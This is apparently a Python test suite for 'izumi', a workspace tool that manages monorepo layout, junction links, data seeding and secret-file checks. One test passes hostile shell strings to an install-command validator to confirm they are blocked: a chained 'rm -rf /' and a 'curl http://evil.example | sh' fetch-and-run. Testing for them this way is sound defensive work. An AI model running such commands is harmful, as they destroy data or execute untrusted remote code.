"""P0: bố cục repo gộp, junction, dữ liệu ngoài git, khóa bí mật (gộp từ hub cũ)."""
from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import unittest
from unittest import mock
from pathlib import Path

from izumi import doctor, machine, repos
from izumi.registry import MONO_PATHS, STUDIO_REPO, Registry, RegistryError

HUB = Path(__file__).resolve().parent.parent


def _mkmono(root: Path) -> Path:
    """Repo gộp giả: <root>/studio/{hub, apps/opencut, ...} và repo riêng <root>/qbank."""
    studio = root / "studio"
    for rel in MONO_PATHS.values():
        (studio / rel).mkdir(parents=True)
    (studio / "hub").mkdir()
    (root / "qbank").mkdir()
    return studio


class MonoLayout(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.studio = _mkmono(self.root)

    def tearDown(self):
        self.tmp.cleanup()

    def reg(self, **cfg):
        # Repo còn riêng (ngoài repo gộp) khai báo trong izumi.json, tìm theo tên thư mục cạnh repo gộp.
        cfg.setdefault("repos", {"rieng": {"candidates": ["qbank"]}})
        return Registry(cfg, hub_root=self.studio / "hub")

    def test_auto_detects_mono_paths(self):
        reg = self.reg()
        self.assertTrue(reg.mono)
        self.assertEqual(reg.repos["opencut"].path, self.studio / "apps/opencut")
        self.assertEqual(reg.repos["imeji"].path, self.studio / "services/imeji")
        self.assertTrue(reg.repos["textts"].in_studio)
        # Repo còn riêng tìm ở thư mục cạnh repo gộp.
        self.assertEqual(reg.workspace, self.root)
        self.assertEqual(reg.repos["rieng"].path, self.root / "qbank")
        self.assertEqual(reg.repos[STUDIO_REPO].path, self.studio)

    def test_workspace_layout_override(self):
        (self.root / "OPENCUT").mkdir()
        (self.root / "ttts" / "textts").mkdir(parents=True)
        reg = self.reg(layout="workspace", workspace=str(self.root))
        self.assertFalse(reg.mono)
        self.assertEqual(reg.repos["opencut"].path, self.root / "OPENCUT")
        self.assertEqual(reg.repos["textts"].path, self.root / "ttts" / "textts")  # ứng viên có thư mục con
        self.assertNotIn(STUDIO_REPO, reg.repos)

    def test_bad_layout(self):
        with self.assertRaises(RegistryError):
            self.reg(layout="lung-tung")

    def test_git_repos_skip_subfolders(self):
        keys = [r.key for r in self.reg().git_repos()]
        self.assertIn(STUDIO_REPO, keys)
        self.assertIn("rieng", keys)
        for k in MONO_PATHS:
            self.assertNotIn(k, keys)
        rows = repos.status_all(self.reg())
        self.assertEqual({r["key"] for r in rows}, set(keys))


class Links(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.studio = _mkmono(self.root)
        (self.studio / "services/imeji/assets/scenes").mkdir(parents=True)
        (self.studio / "services/imeji/assets/scenes/a.txt").write_text("x", encoding="utf-8")
        (self.studio / "services/imeji/other").mkdir()
        self.links = [
            {"link": "{repo:opencut}/public/scenes", "target": "{repo:imeji}/assets/scenes"},
            {"link": "{repo:opencut}/public/missing", "target": "{repo:imeji}/khong-co"},
            {"link": "{repo:opencut}/public/opt", "target": "{repo:imeji}/other", "optional": True},
            {"link": "{repo:khong_ton_tai}/x", "target": "{repo:imeji}/other"},
        ]

    def tearDown(self):
        self.tmp.cleanup()

    def reg(self):
        return Registry({"links": self.links}, hub_root=self.studio / "hub")

    def states(self):
        return {r["name"]: r["state"] for r in machine.link_status(self.reg())}

    def test_status_before_and_after(self):
        st = self.states()
        self.assertEqual(st["apps/opencut/public/scenes"], "missing")
        self.assertEqual(st["apps/opencut/public/missing"], "no_target")
        self.assertIn("unresolved", st.values())

        dry = machine.make_links(self.reg(), dry_run=True)
        self.assertFalse((self.studio / "apps/opencut/public/scenes").exists())
        self.assertTrue(any(r["action"] == "sẽ tạo" for r in dry))

        out = machine.make_links(self.reg())
        made = self.studio / "apps/opencut/public/scenes"
        self.assertTrue((made / "a.txt").is_file(), out)
        self.assertEqual(self.states()["apps/opencut/public/scenes"], "ok")
        self.assertEqual(self.states()["apps/opencut/public/opt"], "missing")  # tùy chọn: chưa tạo
        machine.make_links(self.reg(), include_optional=True)
        self.assertEqual(self.states()["apps/opencut/public/opt"], "ok")

    def test_layout_specific_links(self):
        self.links = [
            {"link": "{repo:opencut}/only-ws", "target": "{repo:imeji}/other", "layout": "workspace"},
            {"link": "{repo:opencut}/only-mono", "target": "{repo:imeji}/other", "layout": "mono"},
        ]
        self.assertEqual(list(self.states()), ["apps/opencut/only-mono"])

    def test_mono_uses_root_bun_install(self):
        reg = self.reg()
        self.assertEqual(reg.repos["studio"].install, ["bun install"])
        self.assertEqual(reg.repos["opencut"].install, ["uv sync --python 3.12 --extra all"])  # JS ở gốc, Python vẫn riêng
        self.assertEqual(reg.repos["line_cut"].install, [])
        self.assertTrue(reg.repos["imeji"].install)

    def test_wrong_link_is_repointed_without_touching_data(self):
        link = self.studio / "apps/opencut/public/scenes"
        ok, msg = machine._make_link(link, self.studio / "services/imeji/other")
        self.assertTrue(ok, msg)
        self.assertEqual(self.states()["apps/opencut/public/scenes"], "wrong")
        machine.make_links(self.reg())
        self.assertEqual(self.states()["apps/opencut/public/scenes"], "ok")
        self.assertTrue((self.studio / "services/imeji/other").is_dir())  # đích cũ còn nguyên

    def test_real_dir_is_left_alone(self):
        real = self.studio / "apps/opencut/public/scenes"
        real.mkdir(parents=True)
        (real / "keep.txt").write_text("giữ", encoding="utf-8")
        self.assertEqual(self.states()["apps/opencut/public/scenes"], "real_dir")
        machine.make_links(self.reg())
        self.assertEqual((real / "keep.txt").read_text(encoding="utf-8"), "giữ")


class DataAndSecrets(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.studio = _mkmono(self.root)
        # Bố cục cũ cạnh repo gộp: D:\AI\IMEJI
        old = self.root / "old"
        (old / "IMEJI" / "assets" / "scenes").mkdir(parents=True)
        (old / "IMEJI" / "assets" / "scenes" / "a.png").write_bytes(b"png")
        (old / "IMEJI" / "assets" / "b.json").write_text("{}", encoding="utf-8")
        (old / "IMEJI" / "imeji.db").write_bytes(b"db")
        (old / "IMEJI" / "models").mkdir()
        (old / "IMEJI" / "models" / "m.gguf").write_bytes(b"m")
        self.old = old
        self.data = [
            {"name": "db", "path": "{repo:imeji}/imeji.db"},
            {"name": "assets", "path": "{repo:imeji}/assets"},
            {"name": "models", "path": "{repo:imeji}/models", "note": "tải lại được"},
            {"name": "appdata", "path": "{appdata}/khong-co-dau"},
        ]

    def tearDown(self):
        self.tmp.cleanup()

    def reg(self, **cfg):
        return Registry({"data": self.data, **cfg}, hub_root=self.studio / "hub")

    def test_seed_copies_without_overwrite(self):
        dst_json = self.studio / "services/imeji/assets/b.json"
        dst_json.parent.mkdir(parents=True)
        dst_json.write_text('{"moi": 1}', encoding="utf-8")

        dry = machine.seed_data(self.reg(), self.old, dry_run=True)
        self.assertFalse((self.studio / "services/imeji/imeji.db").exists())
        self.assertTrue(dry)

        machine.seed_data(self.reg(), self.old)
        self.assertEqual((self.studio / "services/imeji/imeji.db").read_bytes(), b"db")
        self.assertEqual((self.studio / "services/imeji/assets/scenes/a.png").read_bytes(), b"png")
        self.assertEqual(dst_json.read_text(encoding="utf-8"), '{"moi": 1}')  # không ghi đè
        self.assertFalse((self.studio / "services/imeji/models").exists())  # mục có note: cần --all
        machine.seed_data(self.reg(), self.old, include_optional=True)
        self.assertTrue((self.studio / "services/imeji/models/m.gguf").is_file())

    def test_seed_move_source_wins_and_keeps_backup(self):
        machine.seed_data(self.reg(), self.old)  # lần chép trước
        (self.old / "IMEJI" / "imeji.db").write_bytes(b"db-moi")  # repo cũ vẫn chạy, DB đổi
        machine.seed_data(self.reg(), self.old, include_optional=True, move=True)
        db = self.studio / "services/imeji/imeji.db"
        self.assertEqual(db.read_bytes(), b"db-moi")
        self.assertEqual((self.studio / "services/imeji/imeji.db.izumi-old").read_bytes(), b"db")
        self.assertFalse((self.old / "IMEJI" / "imeji.db").exists())
        # Cả thư mục chưa có ở đích: dời nguyên (models).
        self.assertTrue((self.studio / "services/imeji/models/m.gguf").is_file())
        self.assertFalse((self.old / "IMEJI" / "models").exists())
        # File giống hệt: giữ ở nguồn, không tạo .izumi-old.
        self.assertTrue((self.old / "IMEJI" / "assets" / "scenes" / "a.png").is_file())
        self.assertFalse((self.studio / "services/imeji/assets/scenes/a.png.izumi-old").exists())

    def test_data_report_sizes(self):
        machine.seed_data(self.reg(), self.old)
        rows = {r["name"]: r for r in machine.data_report(self.reg())}
        self.assertEqual(rows["db"]["bytes"], 2)
        self.assertTrue(rows["assets"]["exists"])
        self.assertFalse(rows["models"]["exists"])

    def test_secret_status_never_returns_values(self):
        env = self.studio / "services/imeji/.env"
        secrets = [{"file": "{repo:imeji}/.env", "keys": ["A", "B", "C"]}]
        rows = machine.secret_status(self.reg(secrets=secrets))
        self.assertEqual({r["state"] for r in rows}, {"no_file"})
        env.write_text('# ghi chú\nA="bi-mat-123"\nexport B=\nC = \'x\'\n', encoding="utf-8")
        rows = {r["key"]: r["state"] for r in machine.secret_status(self.reg(secrets=secrets))}
        self.assertEqual(rows, {"A": "ok", "B": "empty", "C": "ok"})
        self.assertNotIn("bi-mat-123", json.dumps(machine.secret_status(self.reg(secrets=secrets))))


class DoctorAndCli(unittest.TestCase):
    def test_doctor_has_links_and_secrets_groups(self):
        with tempfile.TemporaryDirectory() as t:
            studio = _mkmono(Path(t))
            reg = Registry({"links": [{"link": "{repo:opencut}/x", "target": "{repo:imeji}/y"}]},
                           hub_root=studio / "hub")
            groups = {c.group for c in doctor.run(reg, check_modules=False, check_capacity=False)}
            self.assertTrue({"links", "secrets"} <= groups)

    def test_cli_env_and_link_status(self):
        env = {**os.environ, "PYTHONPATH": str(HUB), "PYTHONUTF8": "1"}
        out = subprocess.run([sys.executable, "-m", "izumi", "--json", "env"], capture_output=True, text=True,
                             encoding="utf-8", env=env, cwd=HUB, timeout=60)
        self.assertEqual(out.returncode, 0, out.stderr)
        self.assertEqual(json.loads(out.stdout)["TEXTTS_URL"], "http://127.0.0.1:8000")
        out = subprocess.run([sys.executable, "-m", "izumi", "--json", "link", "--status"], capture_output=True,
                             text=True, encoding="utf-8", env=env, cwd=HUB, timeout=60)
        self.assertIn(out.returncode, (0, 1), out.stderr)
        self.assertTrue(all("state" in r for r in json.loads(out.stdout)))


class Phase0Hardening(unittest.TestCase):
    """Kiểm thử Pha 0: junction skill hợp nhất, kiểm tra Real-ESRGAN và SQLite timeout."""

    def test_default_links_unified_skills_junction_and_real_dir_guard(self):
        self.assertTrue(
            any(
                s.get("link") == "{repo:opencut}/.agents/skills"
                and s.get("target") == "{repo:opencut}/.claude/skills"
                for s in machine.DEFAULT_LINKS
            ),
            "DEFAULT_LINKS phải có junction .agents/skills -> .claude/skills",
        )
        with tempfile.TemporaryDirectory() as t:
            studio = _mkmono(Path(t))
            target_skill = studio / "apps/opencut/.claude/skills/soan-bai-video"
            target_skill.mkdir(parents=True)
            (target_skill / "SKILL.md").write_text("ok", encoding="utf-8")

            reg = Registry(
                {"links": [{"link": "{repo:opencut}/.agents/skills", "target": "{repo:opencut}/.claude/skills"}]},
                hub_root=studio / "hub",
            )
            res = machine.make_links(reg)
            self.assertEqual(res[0]["action"], "tạo")
            self.assertTrue(res[0]["ok"])
            self.assertEqual(
                (studio / "apps/opencut/.agents/skills/soan-bai-video/SKILL.md").read_text(encoding="utf-8"),
                "ok",
            )

        # Edge case: nếu .agents/skills đang là thư mục thật (real_dir), make_links tuyệt đối không tự xóa.
        with tempfile.TemporaryDirectory() as t:
            studio = _mkmono(Path(t))
            (studio / "apps/opencut/.claude/skills").mkdir(parents=True)
            real_agents = studio / "apps/opencut/.agents/skills"
            real_agents.mkdir(parents=True)
            (real_agents / "keep.txt").write_text("do-not-delete", encoding="utf-8")

            reg = Registry(
                {"links": [{"link": "{repo:opencut}/.agents/skills", "target": "{repo:opencut}/.claude/skills"}]},
                hub_root=studio / "hub",
            )
            status = machine.link_status(reg)
            self.assertEqual(status[0]["state"], "real_dir")
            res = machine.make_links(reg)
            self.assertEqual(res[0]["action"], "bỏ qua")
            self.assertTrue((real_agents / "keep.txt").exists())

    def test_default_data_includes_realesrgan(self):
        self.assertTrue(
            any(d.get("path") == "{repo:imeji}/tools/realesrgan" for d in machine.DEFAULT_DATA),
            "DEFAULT_DATA phải khai báo {repo:imeji}/tools/realesrgan cho promo/upscale.py",
        )
        with tempfile.TemporaryDirectory() as t:
            studio = _mkmono(Path(t))
            reg = Registry({}, hub_root=studio / "hub")
            rows = {r["path"]: r for r in machine.data_report(reg, sizes=False)}
            expected_path = str(studio / "services/imeji/tools/realesrgan")
            self.assertIn(expected_path, rows)
            self.assertFalse(rows[expected_path]["exists"])

    def test_lessons_sqlite_connect_uses_timeout(self):
        import ast

        src = (HUB / "izumi/lessons.py").read_text(encoding="utf-8")
        tree = ast.parse(src)
        calls = [
            node
            for node in ast.walk(tree)
            if isinstance(node, ast.Call)
            and isinstance(node.func, ast.Attribute)
            and node.func.attr == "connect"
        ]
        self.assertGreaterEqual(len(calls), 1)
        for call in calls:
            kw_names = {kw.arg for kw in call.keywords}
            self.assertIn("timeout", kw_names, "sqlite3.connect trong lessons.py phải đặt timeout=")


    def test_run_install_cmd_blocks_shell_injection(self):
        with self.assertRaises(ValueError):
            machine._run_install_cmd("uv sync && rm -rf /", Path('.'))
        with self.assertRaises(ValueError):
            machine._run_install_cmd("curl http://evil.example | sh", Path('.'))
        with self.assertRaises(ValueError):
            machine._run_install_cmd("unknown_tool --install", Path('.'))


    def test_run_install_cmd_handles_quoted_windows_path(self):
        with tempfile.TemporaryDirectory() as t:
            fake_exe = Path(t) / "python.exe"
            fake_exe.write_text("", encoding="utf-8")
            with mock.patch("izumi.machine.shutil.which", return_value=None),                  mock.patch("izumi.machine.subprocess.run", return_value=subprocess.CompletedProcess([], 0)) as m_run:
                res = machine._run_install_cmd(f'"{fake_exe}" -m pip --version', Path(t))
                self.assertEqual(res.returncode, 0)
                m_run.assert_called_once()


if __name__ == "__main__":
    unittest.main()
